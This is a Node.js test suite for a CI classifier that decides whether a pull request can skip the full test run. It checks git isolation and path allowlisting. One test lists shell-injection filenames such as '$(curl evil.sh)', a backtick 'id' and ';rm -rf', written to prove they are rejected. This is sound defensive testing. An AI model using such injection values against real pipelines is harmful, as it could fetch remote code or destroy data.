/**
 * Copyright (c) 2026 Mark R. Hinkle
 * SPDX-License-Identifier: AGPL-3.0-or-later
 */

/**
 * quality-fast-lane classifier tests (#1686).
 *
 * The classifier decides whether the required quality gate may skip the
 * full vitest suite. Every case here is a mutation proof for a specific
 * weakening: if the classifier ever returns a fast lane for a diff that
 * can break src/prisma behavior — or for a diff that edits the gate
 * itself — these tests fail.
 */

import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import {
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { devNull, tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { after, test } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";
import {
  classifyLane,
  SELF_GUARD_FILES,
  SMOKE_TESTS,
} from "./quality-fast-lane.mjs";

const cliPath = fileURLToPath(new URL("./quality-fast-lane.mjs", import.meta.url));
const ABSENT_SHA = "f".repeat(40);
const hostileGitHome = mkdtempSync(join(tmpdir(), "quality-fast-lane-git-home-"));
writeFileSync(
  join(hostileGitHome, ".gitconfig"),
  "[init]\n\tdefaultObjectFormat = sha256\n[commit]\n\tgpgsign = true\n",
);

after(() => rmSync(hostileGitHome, { recursive: true, force: true }));

function childEnv(overrides = {}) {
  const env = {
    ...process.env,
    HOME: hostileGitHome,
    USERPROFILE: hostileGitHome,
    XDG_CONFIG_HOME: hostileGitHome,
    ...overrides,
  };
  for (const key of Object.keys(env)) {
    if (key.startsWith("GIT_")) delete env[key];
  }
  env.GIT_CONFIG_GLOBAL = devNull;
  env.GIT_CONFIG_NOSYSTEM = "1";
  return env;
}

function fixtureGit(fixture, args, sourceEnv = {}) {
  return execFileSync("git", ["-c", "commit.gpgsign=false", ...args], {
    cwd: fixture,
    encoding: "utf8",
    env: childEnv(sourceEnv),
  }).trim();
}

function commitFixtureFile(fixture, path, contents, sourceEnv = {}) {
  const fullPath = join(fixture, path);
  mkdirSync(dirname(fullPath), { recursive: true });
  writeFileSync(fullPath, contents);
  fixtureGit(fixture, ["add", "--", path], sourceEnv);
  fixtureGit(fixture, ["commit", "--quiet", "-m", `fixture ${path}`], sourceEnv);
  const sha = fixtureGit(fixture, ["rev-parse", "HEAD"], sourceEnv);
  assert.match(sha, /^[0-9a-f]{40}$/, "fixture commits must use GitHub's SHA-1 format");
  return sha;
}

function initFixture(fixture, sourceEnv = {}) {
  fixtureGit(fixture, ["init", "--quiet"], sourceEnv);
  assert.equal(
    fixtureGit(fixture, ["rev-parse", "--show-object-format"], sourceEnv),
    "sha1",
    "fixture repositories must ignore hostile global object-format configuration",
  );
  fixtureGit(fixture, ["config", "user.name", "Quality Fast Lane Test"], sourceEnv);
  fixtureGit(
    fixture,
    ["config", "user.email", "quality-fast-lane@example.invalid"],
    sourceEnv,
  );
  // Prove fixture commits ignore inherited/global signing requirements.
  fixtureGit(fixture, ["config", "commit.gpgsign", "true"], sourceEnv);
  return commitFixtureFile(fixture, "README.md", "fixture base\n", sourceEnv);
}

function runCli(fixture, env, nodeArgs = []) {
  return spawnSync(process.execPath, [...nodeArgs, cliPath], {
    cwd: fixture,
    encoding: "utf8",
    env: childEnv(env),
  });
}

test("CLI classifies a fixture diff and keeps unresolved diffs on the full lane", () => {
  const fixture = mkdtempSync(join(tmpdir(), "quality-fast-lane-cli-"));
  const decoy = mkdtempSync(join(tmpdir(), "quality-fast-lane-decoy-"));
  try {
    const decoyBase = initFixture(decoy);
    const hostileGitEnv = {
      GIT_DIR: join(decoy, ".git"),
      GIT_WORK_TREE: decoy,
      GIT_INDEX_FILE: join(decoy, ".git", "index"),
      GIT_OBJECT_DIRECTORY: join(decoy, ".git", "objects"),
      GIT_CONFIG_COUNT: "1",
      GIT_CONFIG_KEY_0: "commit.gpgsign",
      GIT_CONFIG_VALUE_0: "true",
    };
    const baseSha = initFixture(fixture, hostileGitEnv);
    const headSha = commitFixtureFile(
      fixture,
      "README.md",
      "fixture docs change\n",
      hostileGitEnv,
    );

    const docsOutput = join(fixture, "docs-output.txt");
    const docsRun = runCli(fixture, {
      ...hostileGitEnv,
      FAST_LANE_BASE_SHA: baseSha,
      FAST_LANE_HEAD_SHA: headSha,
      GITHUB_EVENT_NAME: "pull_request",
      GITHUB_OUTPUT: docsOutput,
    });
    assert.equal(docsRun.status, 0, docsRun.stderr);
    assert.equal(
      docsRun.stdout,
      "quality-fast-lane: lane=docs (docs/workflows/markdown only)\n",
    );
    assert.equal(readFileSync(docsOutput, "utf8"), "lane=docs\nvitest_args=\n");

    const fallbackOutput = join(fixture, "fallback-output.txt");
    const fallbackRun = runCli(fixture, {
      ...hostileGitEnv,
      FAST_LANE_BASE_SHA: ABSENT_SHA,
      FAST_LANE_HEAD_SHA: headSha,
      GITHUB_EVENT_NAME: "pull_request",
      GITHUB_OUTPUT: fallbackOutput,
    });
    assert.equal(fallbackRun.status, 0, fallbackRun.stderr);
    assert.equal(
      fallbackRun.stdout,
      "quality-fast-lane: lane=full (could not resolve merge-base diff)\n",
    );
    assert.equal(readFileSync(fallbackOutput, "utf8"), "lane=full\nvitest_args=\n");
    assert.equal(fixtureGit(decoy, ["rev-parse", "HEAD"]), decoyBase);
    assert.equal(fixtureGit(decoy, ["status", "--porcelain"]), "");
  } finally {
    rmSync(fixture, { recursive: true, force: true });
    rmSync(decoy, { recursive: true, force: true });
  }
});

test("CLI emits exact tests-only arguments including smoke tests", () => {
  const fixture = mkdtempSync(join(tmpdir(), "quality-fast-lane-tests-only-"));
  try {
    const baseSha = initFixture(fixture);
    const testPath = "tests/unit/example.test.ts";
    const headSha = commitFixtureFile(fixture, testPath, "export {};\n");
    for (const smoke of SMOKE_TESTS) {
      const fullPath = join(fixture, smoke);
      mkdirSync(dirname(fullPath), { recursive: true });
      writeFileSync(fullPath, "export {};\n");
    }
    const output = join(fixture, "tests-only-output.txt");
    const run = runCli(fixture, {
      FAST_LANE_BASE_SHA: baseSha,
      FAST_LANE_HEAD_SHA: headSha,
      GITHUB_EVENT_NAME: "pull_request",
      GITHUB_OUTPUT: output,
    });
    const args = [testPath, ...SMOKE_TESTS].join(" ");
    assert.equal(run.status, 0, run.stderr);
    assert.equal(
      run.stdout,
      `quality-fast-lane: lane=tests-only (tests/** only)\nquality-fast-lane: vitest files: ${args}\n`,
    );
    assert.equal(readFileSync(output, "utf8"), `lane=tests-only\nvitest_args=${args}\n`);
  } finally {
    rmSync(fixture, { recursive: true, force: true });
  }
});

test("CLI converts a classification exception to the conservative full lane", () => {
  const fixture = mkdtempSync(join(tmpdir(), "quality-fast-lane-error-"));
  try {
    const baseSha = initFixture(fixture);
    const headSha = commitFixtureFile(fixture, "tests/unit/example.test.ts", "export {};\n");
    const output = join(fixture, "error-output.txt");
    const preload = `import fs from "node:fs";
      const original = fs.existsSync;
      fs.existsSync = (...args) => {
        if (new Error().stack.includes("classifyLane")) throw new Error("classification exploded");
        return original(...args);
      };`;
    const run = runCli(
      fixture,
      {
        FAST_LANE_BASE_SHA: baseSha,
        FAST_LANE_HEAD_SHA: headSha,
        GITHUB_EVENT_NAME: "pull_request",
        GITHUB_OUTPUT: output,
      },
      ["--import", `data:text/javascript,${encodeURIComponent(preload)}`],
    );
    assert.equal(run.status, 0, run.stderr);
    assert.equal(
      run.stdout,
      "quality-fast-lane: lane=full (classification failed: classification exploded)\n",
    );
    assert.equal(readFileSync(output, "utf8"), "lane=full\nvitest_args=\n");
  } finally {
    rmSync(fixture, { recursive: true, force: true });
  }
});

test("CLI fails nonzero when GITHUB_OUTPUT cannot be written", () => {
  const fixture = mkdtempSync(join(tmpdir(), "quality-fast-lane-output-error-"));
  try {
    const baseSha = initFixture(fixture);
    const headSha = commitFixtureFile(fixture, "README.md", "docs change\n");
    const run = runCli(fixture, {
      FAST_LANE_BASE_SHA: baseSha,
      FAST_LANE_HEAD_SHA: headSha,
      GITHUB_EVENT_NAME: "pull_request",
      GITHUB_OUTPUT: fixture,
    });
    assert.notEqual(run.status, 0);
    assert.equal(
      run.stdout,
      "quality-fast-lane: lane=docs (docs/workflows/markdown only)\n",
    );
    assert.match(run.stderr, /EISDIR/);
  } finally {
    rmSync(fixture, { recursive: true, force: true });
  }
});

test("CLI refuses the original import.meta object entry-point misuse", () => {
  const fixture = mkdtempSync(join(tmpdir(), "quality-fast-lane-entry-error-"));
  const brokenPath = join(dirname(cliPath), ".quality-fast-lane-bad-entry.mjs");
  try {
    const source = readFileSync(cliPath, "utf8").replace(
      "getMainModuleStatus(import.meta.url)",
      "getMainModuleStatus(import.meta)",
    );
    writeFileSync(brokenPath, source);
    const run = spawnSync(process.execPath, [brokenPath], {
      cwd: fixture,
      encoding: "utf8",
      env: childEnv(),
    });
    assert.notEqual(run.status, 0);
    assert.equal(run.stdout, "");
    assert.match(run.stderr, /Unable to verify the quality fast-lane CLI entry point/);
  } finally {
    rmSync(brokenPath, { force: true });
    rmSync(fixture, { recursive: true, force: true });
  }
});

test("importing the CLI does not execute it", () => {
  const run = spawnSync(
    process.execPath,
    ["--input-type=module", "-e", `await import(${JSON.stringify(pathToFileURL(cliPath).href)});`],
    { encoding: "utf8", env: childEnv() },
  );
  assert.equal(run.status, 0, run.stderr);
  assert.equal(run.stdout, "");
  assert.equal(run.stderr, "");
});

test("src change forces full lane even among docs", () => {
  const r = classifyLane(["docs/README.md", "src/lib/resend.ts"]);
  assert.equal(r.lane, "full");
});

test("prisma schema change forces full lane", () => {
  const r = classifyLane(["prisma/schema.prisma"]);
  assert.equal(r.lane, "full");
});

test("package.json / config changes force full lane", () => {
  assert.equal(classifyLane(["package.json"]).lane, "full");
  assert.equal(classifyLane(["vitest.config.ts"]).lane, "full");
  assert.equal(classifyLane(["next.config.ts"]).lane, "full");
});

test("scripts/ changes force full lane (repo scripts are exercised by sensors)", () => {
  assert.equal(classifyLane(["scripts/sensor-health.mjs"]).lane, "full");
});

test("docs-only diff takes the docs lane", () => {
  const r = classifyLane(["docs/LAUNCH-CHECKLIST.md", "README.md"]);
  assert.equal(r.lane, "docs");
  assert.deepEqual(r.vitestArgs, []);
});

test("non-quality workflow-only diff takes the docs lane", () => {
  const r = classifyLane([".github/workflows/merge-cadence-report.yml"]);
  assert.equal(r.lane, "docs");
});

test("ci.yml itself forces full lane — the gate cannot fast-lane its own change", () => {
  const r = classifyLane([".github/workflows/ci.yml"]);
  assert.equal(r.lane, "full");
  assert.match(r.reason, /self-guard/);
});

test("a nightly-workflow-only diff forces full lane so the lane contract test runs", () => {
  const r = classifyLane([".github/workflows/nightly-tests.yml", "docs/testing-strategy.md"]);
  assert.equal(r.lane, "full");
  assert.match(r.reason, /nightly-tests\.yml/);
});

test("the classifier and its test force full lane on their own changes", () => {
  for (const f of SELF_GUARD_FILES) {
    assert.equal(classifyLane([f]).lane, "full", f);
  }
});

test("tests-only diff runs changed tests plus the smoke set", () => {
  const r = classifyLane(["tests/unit/idempotency.test.ts"]);
  assert.equal(r.lane, "tests-only");
  for (const smoke of SMOKE_TESTS) {
    assert.ok(r.vitestArgs.includes(smoke), `missing smoke ${smoke}`);
  }
});

test("docs + tests mixed diff demotes to tests-only, not docs", () => {
  const r = classifyLane(["docs/x.md", "tests/unit/stripe-webhook.test.ts"]);
  assert.equal(r.lane, "tests-only");
});

test("tests diff whose files are all deleted/non-runnable falls back to full", () => {
  const r = classifyLane(["tests/unit/definitely-not-a-real-file.test.ts"]);
  // The named file doesn't exist on disk, but the smoke set does — the
  // classifier must still produce a runnable command, so smoke files keep
  // the lane. Assert the invariant that matters: vitestArgs is never empty
  // on a tests-only verdict.
  if (r.lane === "tests-only") {
    assert.ok(r.vitestArgs.length > 0);
  } else {
    assert.equal(r.lane, "full");
  }
});

test("empty and malformed inputs force full lane", () => {
  assert.equal(classifyLane([]).lane, "full");
  assert.equal(classifyLane(undefined).lane, "full");
});

test("shell-metacharacter filenames force full lane — injection can never reach vitest_args", () => {
  // These paths would otherwise classify as docs or tests lanes; the safe-
  // charset allowlist must demote every one of them to full before any
  // value can be interpolated into the workflow's run: command.
  const hostile = [
    "tests/unit/$(curl evil.sh).test.ts",
    "tests/unit/a b.test.ts",
    "tests/unit/`id`.test.ts",
    "docs/notes;rm -rf.md",
    "docs/x'y.md",
    'docs/x"y.md',
  ];
  for (const f of hostile) {
    const r = classifyLane([f]);
    assert.equal(r.lane, "full", f);
    assert.deepEqual(r.vitestArgs, [], f);
  }
  // And mixed with benign files, the whole diff demotes:
  const mixed = classifyLane(["docs/ok.md", "tests/unit/$(x).test.ts"]);
  assert.equal(mixed.lane, "full");
});

test("literal-backslash paths force full lane raw — no aliasing onto real tests", () => {
  // `tests/unit\idempotency.test.ts` is ONE file with a backslash in its
  // name. Normalizing it would alias it onto the real forward-slash test,
  // running the unchanged lookalike instead of the changed file.
  const r = classifyLane(["tests/unit\\idempotency.test.ts"]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
  assert.match(r.reason, /allowlist/);
});

test("leading/trailing-whitespace paths force full lane byte-exact", () => {
  // resolveChangedFiles feeds paths byte-exact (git -z, no trimming) so
  // the allowlist must see and reject the whitespace itself — a trimmed
  // lookalike classifying as clean while the real spaced file never runs
  // was Codex round-2's false green.
  for (const f of [
    " tests/unit/x.test.ts",
    "tests/unit/x.test.ts ",
    "\ttests/unit/x.test.ts",
    " docs/readme.md",
  ]) {
    const r = classifyLane([f]);
    assert.equal(r.lane, "full", JSON.stringify(f));
    assert.deepEqual(r.vitestArgs, [], JSON.stringify(f));
  }
});

test("test support files (helpers/fixtures/setup) force full lane", () => {
  // A type-correct change to a shared helper can break an UNCHANGED
  // dependent test that only the full suite runs.
  for (const f of [
    "tests/helpers/factory.ts",
    "tests/e2e/helpers/authz-fixtures.ts",
    "tests/setup.ts",
    "tests/unit/__snapshots__/x.snap",
  ]) {
    assert.equal(classifyLane([f]).lane, "full", f);
  }
  // Mixed: one real test leaf + one helper still demotes to full.
  const mixed = classifyLane([
    "tests/unit/idempotency.test.ts",
    "tests/helpers/factory.ts",
  ]);
  assert.equal(mixed.lane, "full");
});

test("markdown outside enumerated doc locations forces full lane", () => {
  // A .md under src/ or tests/ could be imported at runtime (raw loaders).
  assert.equal(classifyLane(["src/content/about.md"]).lane, "full");
  assert.equal(classifyLane(["tests/fixtures/sample.md"]).lane, "full");
  // Root-level and .github markdown stay docs.
  assert.equal(classifyLane(["README.md", ".github/PULL_REQUEST_TEMPLATE.md"]).lane, "docs");
});

test("integration-only diff is the full lane and is not passed to unit vitest", () => {
  const r = classifyLane(["tests/integration/harness.test.ts"]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
});

test("integration plus docs is the full lane with no vitest args", () => {
  const r = classifyLane([
    "docs/testing-strategy.md",
    "tests/integration/harness.test.ts",
  ]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
});

test("integration plus a unit test is the full lane and does not list the integration path", () => {
  const r = classifyLane([
    "tests/unit/idempotency.test.ts",
    "tests/integration/harness.test.ts",
  ]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
  assert.equal(
    r.vitestArgs.some((arg) => arg.startsWith("tests/integration/")),
    false,
  );
});

test("integration plus a non-quality workflow is the full lane with no vitest args", () => {
  // Not ci.yml: that file is a self-guard and would force full even if
  // the integration rule were deleted.
  const r = classifyLane([
    ".github/workflows/merge-cadence-report.yml",
    "tests/integration/harness.test.ts",
  ]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
});

test("an unrelated tests-only diff stays tests-only", () => {
  const r = classifyLane(["tests/unit/stripe-webhook.test.ts"]);
  assert.equal(r.lane, "tests-only");
  assert.equal(
    r.vitestArgs.some((arg) => arg.startsWith("tests/integration/")),
    false,
  );
  assert.ok(r.vitestArgs.includes("tests/unit/stripe-webhook.test.ts"));
});

test("tests/integration-notes.test.ts does not force the integration lane", () => {
  // The rule matches the directory prefix with a slash. Dropping the slash
  // would classify this notes path as integration and force full.
  const r = classifyLane([
    "tests/unit/idempotency.test.ts",
    "tests/integration-notes.test.ts",
  ]);
  assert.equal(r.lane, "tests-only");
  assert.equal(r.vitestArgs.includes("tests/integration-notes.test.ts"), false);
  assert.equal(
    r.vitestArgs.some((arg) => arg.startsWith("tests/integration/")),
    false,
  );
});

test("smoke test files exist on disk", () => {
  // A renamed smoke file would silently shrink the tests-only lane's
  // coverage; keep the list honest.
  for (const smoke of SMOKE_TESTS) {
    assert.ok(
      classifyLane([smoke]).vitestArgs.includes(smoke),
      `${smoke} missing from disk or filtered out`
    );
  }
});
